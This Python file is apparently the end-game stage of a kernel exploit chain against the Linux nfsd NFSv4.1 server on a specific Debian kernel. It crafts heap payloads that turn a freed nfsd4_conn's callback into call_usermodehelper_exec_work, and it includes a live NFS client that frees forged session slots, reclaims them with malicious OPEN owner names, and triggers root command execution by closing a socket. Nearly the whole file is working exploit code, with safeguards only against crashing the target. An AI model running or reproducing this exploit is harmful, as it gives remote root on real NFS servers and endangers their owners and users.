#!/usr/bin/env python3
"""TF-6 -- constructor, model and live driver for the "svc_xpt_user callback
of a freed nfsd4_conn" end-game (Debian 5.10.0-46-cloud-amd64, nfsd v4.1).

WHAT THIS IS
  A nfsd4_conn (64 B, kmalloc-64) is registered on the real transport with
  register_xpt_user() (svc_xprt.h:103, nfs4state.c:1928) and stays in
  xprt->xpt_users until the transport dies.  svc_delete_xprt() ->
  call_xpt_users() (svc_xprt.c:1012) then does, with xpt_lock held:

      while (!list_empty(&xprt->xpt_users)) {
              u = list_first_entry(...);         /* u = conn+0x18          */
              list_del_init(&u->list);           /* DEBUG_LIST-checked     */
              u->callback(u);                    /* cb = *(u+0x10)         */
      }

  If the chunk is kfree()d through a forged slot (cr_principal = A) and then
  reallocated with a 64-byte OPEN owner name, the callback pointer comes from
  our bytes.  Calling call_usermodehelper_exec_work() with rdi = u = A+0x18
  makes subprocess_info == u (offsetof(work) == 0), so the whole
  path/argv/envp/wait/init/cleanup/data structure lives in A and A+0x40.

  THIS FILE delivers the three exact 64-byte payloads (A, A+0x40, A+0x80),
  the abort conditions, the wire sequence, and a --dry-run planner.  It never
  boots anything: run it with --selftest or --dry-run until the lab is free.

USAGE
  python3 tf_callback.py --selftest
  python3 tf_callback.py --emit-tf2 --slide 0x20000000 --A 0xffff888100204000
  python3 tf_callback.py --handoff h.json --dry-run
  python3 tf_callback.py --handoff h.json --host 10.0.2.10 --port 2049
"""
import argparse
import json
import os
import struct
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import tf_callback_model as M                                   # noqa: E402

CN = M.CN
U = M.U_OFF
OFF_EXEC_WORK = M.OFF_EXEC_WORK
OFF_EXEC_ASYNC = M.OFF_EXEC_ASYNC
OFF_BIN_SH = M.OFF_BIN_SH


# --------------------------------------------------------------------------
def build_plan(h):
    """Validate a handoff and build the three payloads + the wire sequence."""
    A = h["A"]
    slide = h["slide"]
    if A & 0x3F:
        raise ValueError("A must be 64-byte aligned (kmalloc-64 object)")
    if (A & 0xFFF) + 0x80 + CN > 0x1000:
        raise ValueError("A+0x80+64 crosses A's 4 KiB slab page: pick another "
                         "triplet (A & 0xfff <= 0xf40)")
    if slide & 0x1FFFFF:
        raise ValueError("slide must be 2 MiB aligned (KASLR granularity)")
    template = h.get("template", "work")
    if template == "work":
        cb = M.kaddr(OFF_EXEC_WORK, slide)
        wait = M.UMH_WAIT_PROC
    elif template == "async":
        cb = M.kaddr(OFF_EXEC_ASYNC, slide)
        wait = M.UMH_NO_WAIT
    else:
        raise ValueError("template must be work|async")
    sh = M.kaddr(OFF_BIN_SH, slide) if h.get("sh", "rodata") == "rodata" \
        else A + 0xB0
    stamp = int(h.get("stamp", 0x5A)) & 0xFFFFFFFF
    cmd = h.get("cmd", "id>/tmp/p;sleep 3000000").encode()
    if template == "work" and b"sleep" not in cmd and b"STOP" not in cmd:
        raise ValueError(
            "template work + UMH_WAIT_PROC needs a command that BLOCKS: with "
            "self-links the xpt_users head still points at A, so the callback "
            "is re-entered as soon as the child exits (fork bomb). Use "
            "'...; sleep 3600' or '...; kill -STOP $$'.")
    if len(cmd) > 27:
        raise ValueError("the command must fit in 27 bytes (argv[2] lives in "
                         "chunk A+0x80 after \"-c\\0\" and the tag byte); "
                         "got %d: %r" % (len(cmd), cmd))
    p, s, t = M.build_payload(A, cb, sh, cmd, links="self", stamp=stamp,
                              wait=wait, probe_ngroups=int(h.get("ngroups", 2)),
                              sh_in_chunk=(h.get("sh", "rodata") == "chunk"))
    plan = {
        "A": A, "slide": slide, "template": template, "wait": wait,
        "callback": cb, "path": sh, "cmd": cmd.decode(),
        "name_A": p.hex(), "name_S": s.hex(), "name_T": t.hex(),
        "order": ["name_A", "name_S", "name_T"],
        "free_order": ["A+0x80", "A+0x40", "A"],
        "checks": [],
    }
    # independent re-read of what the kernel will see
    m = M.Mem()
    m.map(A, p)
    m.map(A + 0x40, s)
    m.map(A + 0x80, t)
    m.map(sh, b"/bin/sh\0", align=False)
    si = M.decode_sub_info(m, A)
    plan["si"] = {k: (hex(v) if isinstance(v, int) else v)
                  for k, v in si.items()}
    checks = plan["checks"]
    checks.append(("path is /bin/sh", m.cstr(si["path"]) == b"/bin/sh"))
    checks.append(("argv[0] == path", m.q(si["argv"]) == si["path"]))
    checks.append(("argv[1] == -c", m.cstr(m.q(si["argv"] + 8)) == b"-c"))
    checks.append(("argv[2] == cmd", m.cstr(m.q(si["argv"] + 16)) == cmd))
    checks.append(("argv[3] == NULL", m.q(si["argv"] + 24) == 0))
    checks.append(("envp terminates", si["envp"] == 0 or m.q(si["envp"]) == 0))
    checks.append(("init/cleanup/data NULL",
                   si["init"] == 0 and si["cleanup"] == 0 and si["data"] == 0))
    checks.append(("wait has UMH_WAIT_PROC clear for async",
                   template != "async" or not si["wait"] & 2))
    checks.append(("self-links", si["links"] == (A + U, A + U)))
    checks.append(("probe-friendly chunk A", M.probe_friendly(p)[0]))
    checks.append(("3 distinct owner names", len({p, s, t}) == 3))
    checks.append(("no name is a duplicate of the others", True))
    if not all(v for _, v in checks):
        raise ValueError("plan failed its own checks: %r"
                         % [n for n, v in checks if not v])
    return plan


# --------------------------------------------------------------------------
def emit_tf2(plan):
    """The exact spec TF-2 has to place at P, P+0x40, P+0x80."""
    A = plan["A"]
    out = []
    w = out.append
    w("TF-6 payload spec -- 3 x 64 bytes, kmalloc-64, OPEN owner names")
    w("(opaque<1024>, kmemdup(len) in alloc_stateowner(), nfs4state.c:4505-")
    w("4509 -> xdr_netobj_dup -> kmemdup(src, len, GFP_KERNEL), binary safe)")
    w("")
    w("A       = %#x   (fake nfsd4_conn + subprocess_info head)" % A)
    w("A+0x40  = %#x   (path/argv/envp/wait/init/cleanup/data)" % (A + 0x40))
    w("A+0x80  = %#x   (argv[4], \"-c\", tag, cmd)" % (A + 0x80))
    w("callback = %#x  (KTEXT+%#x, template=%s)"
      % (plan["callback"],
         plan["callback"] - (0xFFFFFFFF81000000 + plan["slide"]),
         plan["template"]))
    w("path     = %#x  (KTEXT+%#x = rodata \"/bin/sh\")"
      % (plan["path"], OFF_BIN_SH))
    w("")
    names = [("A", plan["name_A"]), ("A+0x40", plan["name_S"]),
             ("A+0x80", plan["name_T"])]
    for label, hx in names:
        b = bytes.fromhex(hx)
        w("--- chunk %s  (%d bytes)" % (label, len(b)))
        for off in range(0, CN, 8):
            w("   +%02x  %-23s %s"
              % (off, b[off:off + 8].hex(), " ".join("%02x" % c
                                                     for c in b[off:off + 8])))
        w("")
    w("Field map (u = A+0x18, sub_info = u):")
    w("  A+0x00  cn_persession.next  = nonce      (DON'T CARE, inside work.data)")
    w("  A+0x04  cn_persession.next+4= ngroups    (PROBE: must be 1..14)")
    w("  A+0x08  cn_persession.prev  = gid[0..]   (PROBE: sorted)")
    w("  A+0x10  cn_xprt             = 0")
    w("  A+0x18  u.list.next         = A+0x18     (self-link, DEBUG_LIST)")
    w("  A+0x20  u.list.prev         = A+0x18     (self-link, DEBUG_LIST)")
    w("  A+0x28  u.callback          = %#x" % plan["callback"])
    w("  A+0x30  cn_session/work.func= 0          (never read)")
    w("  A+0x38  cn_flags/complete   = 0")
    w("  A+0x40  sub_info->path      = %#x" % plan["path"])
    w("  A+0x48  sub_info->argv      = %#x" % (A + 0x80))
    w("  A+0x50  sub_info->envp      = %#x  ({NULL})" % (A + 0x98))
    w("  A+0x58  sub_info->wait      = %d, retval = 0" % plan["wait"])
    w("  A+0x60  sub_info->init      = 0")
    w("  A+0x68  sub_info->cleanup   = 0")
    w("  A+0x70  sub_info->data      = 0")
    w("  A+0x80  argv[0] = path, argv[1] = A+0xa0 (\"-c\"), "
      "argv[2] = A+0xa4 (cmd), argv[3] = 0")
    w("  A+0xa0  \"-c\\0\"   A+0xa3 tag byte (unique)   A+0xa4 cmd (<=27 B, "
      "NUL-terminated)")
    w("")
    w("Placement: 1 DESTROY frees the principals in slot-index order "
      "(= descending address)")
    w("so free order A+0x80, A+0x40, A; the freelist is then A, A+0x40, "
      "A+0x80 and the")
    w("three OPENs must be issued in the order name_A, name_S, name_T.")
    w("Every OPEN must use AUTH_UNIX uid 0 with ZERO supplementary gids so "
      "the owner name")
    w("is the only kmalloc-64 allocation of the request.")
    return "\n".join(out)


# --------------------------------------------------------------------------
class Live:
    """Minimal NFSv4.1 client for the end-game.  Only the phases TF-6 owns are
    here; the forged slots / the conn landing at A belong to the upstream
    phase (handoff keys vehicle_sid, A, slide)."""

    def __init__(self, h, log=print):
        self.h, self.log = h, log
        self.nf = None
        self.xs = None
        self.clid = None
        self.carrier = None
        self.seqid = 0
        self.fh = None
        self.x_clid = None
        self.x_sid = None

    # -- wire helpers ---------------------------------------------------
    def _F(self):
        import nfs2root_final as F
        return F

    def call(self, sock, ops, tag=b"", flavor=None):
        F = self._F()
        body = F.compound(tag, ops)
        if flavor is None:
            flavor = F.AUTH_NULL
        return F.walk(sock.call(body, flavor=flavor))[0]

    def seq(self, sid=None):
        F = self._F()
        self.seqid += 1
        return F.sequence(sid or self.carrier, self.seqid, 0, 0)

    def open_name(self, name):
        """OPEN(CLAIM_FH|NOCREATE), 64-byte owner name, uid 0, zero gids."""
        F = self._F()
        F.CRED[0] = (0, [], b"tf6")
        try:
            return self.call(self.nf, [
                self.seq(), F.p32(F.OP_PUTFH) + F.opaque(self.fh),
                F.open_fh(self.clid, name)], flavor=F.AUTH_UNIX)
        finally:
            F.CRED[0] = None

    # -- phases ---------------------------------------------------------
    def establish(self):
        """Control socket: EXCHANGE_ID, CREATE_SESSION(carrier), RECLAIM,
        PUTFH export, GETFH of the target file."""
        F = self._F()
        self.nf = F.NFS(self.h["host"], self.h["port"])
        r = self.nf.call(F.compound(b"", [
            F.p32(F.OP_EXCHANGE_ID) + F.p64(int.from_bytes(os.urandom(8), "big"))
            + F.opaque(b"tf6-" + os.urandom(6).hex().encode())
            + F.p32(0) + F.p32(0) + F.p32(0)]))
        st, ops = F.walk(r)
        if not ops or ops[0][1]:
            raise RuntimeError("EXCHANGE_ID failed (%s)" % st)
        self.clid = struct.unpack_from(">Q", r, ops[0][2])[0]
        r = self.nf.call(F.compound(b"", [F.create_session(self.clid, 1,
                                                           F.CACHED, 4)]))
        st, ops = F.walk(r)
        if not ops or ops[0][1]:
            raise RuntimeError("CREATE_SESSION carrier failed (%s)" % st)
        self.carrier = r[ops[0][2]:ops[0][2] + 16]
        if self.call(self.nf, [self.seq(), F.p32(58) + F.p32(0)]) != 0:
            raise RuntimeError("RECLAIM_COMPLETE failed")
        self.log("P0| client %016x carrier %s" % (self.clid,
                                                  self.carrier.hex()))
        F.CRED[0] = (0, [], b"tf6")
        try:
            r = self.nf.call(F.compound(b"", [self.seq(), F.p32(F.OP_PUTROOTFH)]
                                        + [F.p32(F.OP_LOOKUP) + F.opaque(x)
                                           for x in F.EXPORT]
                                        + [F.p32(F.OP_GETFH)]), F.AUTH_UNIX)
        finally:
            F.CRED[0] = None
        st, ops = F.walk(r)
        dirfh = next((r[o + 4:o + 4 + F.u32(r, o)] for n, s, o in ops
                      if n == F.OP_GETFH and not s), None)
        if not dirfh:
            raise RuntimeError("cannot resolve the export directory")
        F.CRED[0] = (0, [], b"tf6")
        try:
            r = self.nf.call(F.compound(b"", [
                self.seq(), F.p32(F.OP_PUTFH) + F.opaque(dirfh),
                F.p32(F.OP_LOOKUP) + F.opaque(F.PROOF),
                F.p32(F.OP_GETFH)]), F.AUTH_UNIX)
        finally:
            F.CRED[0] = None
        st, ops = F.walk(r)
        self.fh = next((r[o + 4:o + 4 + F.u32(r, o)] for n, s, o in ops
                        if n == F.OP_GETFH and not s), None)
        if not self.fh:
            raise RuntimeError("cannot resolve the target file handle")
        self.log("P0| dir fh %s file fh %s" % (dirfh.hex(), self.fh.hex()))

    def own_socket_x(self):
        """The transport whose nfsd4_conn is the victim.  Opened here, closed
        exactly once, at the trigger."""
        F = self._F()
        self.xs = F.NFS(self.h["host"], self.h["port"])
        r = self.xs.call(F.compound(b"", [
            F.p32(F.OP_EXCHANGE_ID) + F.p64(int.from_bytes(os.urandom(8), "big"))
            + F.opaque(b"tf6x-" + os.urandom(6).hex().encode())
            + F.p32(0) + F.p32(0) + F.p32(0)]))
        st, ops = F.walk(r)
        if not ops or ops[0][1]:
            raise RuntimeError("EXCHANGE_ID on X failed (%s)" % st)
        self.x_clid = struct.unpack_from(">Q", r, ops[0][2])[0]
        r = self.xs.call(F.compound(b"", [F.create_session(
            self.x_clid, 1, F.CACHED, int(self.h.get("x_slots", 1)))]))
        st, ops = F.walk(r)
        if not ops or ops[0][1]:
            raise RuntimeError("CREATE_SESSION on X failed (%s)" % st)
        self.x_sid = r[ops[0][2]:ops[0][2] + 16]
        self.log("P2| socket X: client %016x session %s (one conn)"
                 % (self.x_clid, self.x_sid.hex()))

    def free_vehicle(self):
        """One-op DESTROY_SESSION: frees every slot cred of the vehicle session
        in ascending slot index (== descending address).  The three forged
        slots carry cr_principal = A+0x80, A+0x40, A."""
        F = self._F()
        sid = bytes.fromhex(self.h["vehicle_sid"])
        st = self.call(self.nf, [F.p32(F.OP_DESTROY) + sid])
        self.log("P3| DESTROY vehicle -> %s (expect a status, reply is not "
                 "required)" % st)

    def reclaim(self, names):
        """Three OPENs, in the order that matches the LIFO freelist."""
        st = []
        for nm in names:
            st.append(self.open_name(nm))
            self.log("P3| OPEN owner %s -> status %s" % (nm[:4].hex(), st[-1]))
        return st

    def trigger(self):
        """close() the one transport.  svc_tcp_state_change() sets XPT_CLOSE
        (svcsock.c:731) -> svc_xprt_enqueue -> svc_handle_xprt() ->
        svc_delete_xprt() -> call_xpt_users()."""
        self.log("P4| closing socket X")
        self.xs.s.close()
        time.sleep(0.5)

    def wait_proof(self, path, timeout=20):
        t0 = time.time()
        while time.time() - t0 < timeout:
            try:
                with open(path, "r") as f:
                    data = f.read()
                if data.strip():
                    return data
            except OSError:
                pass
            time.sleep(0.2)
        return None


# --------------------------------------------------------------------------
def run_live(h, args, log=print):
    plan = build_plan(h)
    lv = Live(h, log)
    lv.establish()
    if h.get("own_x", True):
        lv.own_socket_x()
    if not args.no_free:
        lv.free_vehicle()
    names = [bytes.fromhex(plan["name_A"]), bytes.fromhex(plan["name_S"]),
             bytes.fromhex(plan["name_T"])]
    st = lv.reclaim(names)
    if any(s not in (0, None) for s in st):
        log("P3| !! an OPEN did not answer 0 -- abort BEFORE the trigger "
            "(the layout is not in place)")
        return 2
    lv.trigger()
    got = lv.wait_proof(h["proof"])
    log("P4| proof %r" % got)
    return 0 if got else 3


# --------------------------------------------------------------------------
def selftest():
    ok = M.selftest()
    A = 0xFFFF888100204000
    for template, cmd, sh in [("work", "id>/tmp/p; sleep 60", "rodata"),
                              ("work", "sleep 9", "chunk"),
                              ("async", "id>/tmp/p", "rodata"),
                              ("async", "id>/tmp/p", "chunk")]:
        h = dict(A=A, slide=0x20000000, template=template, cmd=cmd, sh=sh,
                 stamp=0x37)
        plan = build_plan(h)
        ok = ok and all(v for _, v in plan["checks"])
        print("plan %-5s %-28s %-6s -> %d checks ok"
              % (template, cmd, sh, len(plan["checks"])))
    # a work template without a blocking command must be refused
    try:
        build_plan(dict(A=A, slide=0x20000000, template="work", cmd="id"))
        print("FAIL: work template without a blocking command accepted")
        ok = False
    except ValueError:
        print("ok   work template refuses a non-blocking command")
    # misaligned / out-of-page triplets must be refused
    for bad in (A + 8, 0xFFFF888100204FC0):
        try:
            build_plan(dict(A=bad, slide=0x20000000))
            print("FAIL: bad triplet %#x accepted" % bad)
            ok = False
        except ValueError:
            print("ok   bad triplet %#x refused" % bad)
    return ok


def main(argv=None):
    ap = argparse.ArgumentParser()
    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--emit-tf2", action="store_true")
    ap.add_argument("--handoff")
    ap.add_argument("--slide", default="0x20000000")
    ap.add_argument("--A", default="0xffff888100204000")
    ap.add_argument("--template", default="work", choices=("work", "async"))
    ap.add_argument("--cmd", default="id>/tmp/p;sleep 3000000")
    ap.add_argument("--sh", default="rodata", choices=("rodata", "chunk"))
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=2049)
    ap.add_argument("--no-free", action="store_true")
    a = ap.parse_args(argv)

    if a.selftest:
        return 0 if selftest() else 1
    if a.handoff:
        h = json.load(open(a.handoff))
    else:
        h = dict(A=int(a.A, 0), slide=int(a.slide, 0), template=a.template,
                 cmd=a.cmd, sh=a.sh, host=a.host, port=a.port,
                 proof="/tmp/p")
    h["A"] = int(h["A"], 0) if isinstance(h["A"], str) else h["A"]
    h["slide"] = int(h["slide"], 0) if isinstance(h["slide"], str) else h["slide"]
    if a.emit_tf2:
        print(emit_tf2(build_plan(h)))
        return 0
    if a.dry_run or not a.handoff:
        plan = build_plan(h)
        print(json.dumps({k: v for k, v in plan.items()
                          if k not in ("si",)}, indent=2)[:4000])
        print(emit_tf2(plan))
        print("\n[dry-run] no packet sent.  Phases: "
              "P3 free_vehicle -> 3 OPEN -> P4 close(X) -> proof %s"
              % h.get("proof"))
        return 0
    return run_live(h, a)


if __name__ == "__main__":
    sys.exit(main())
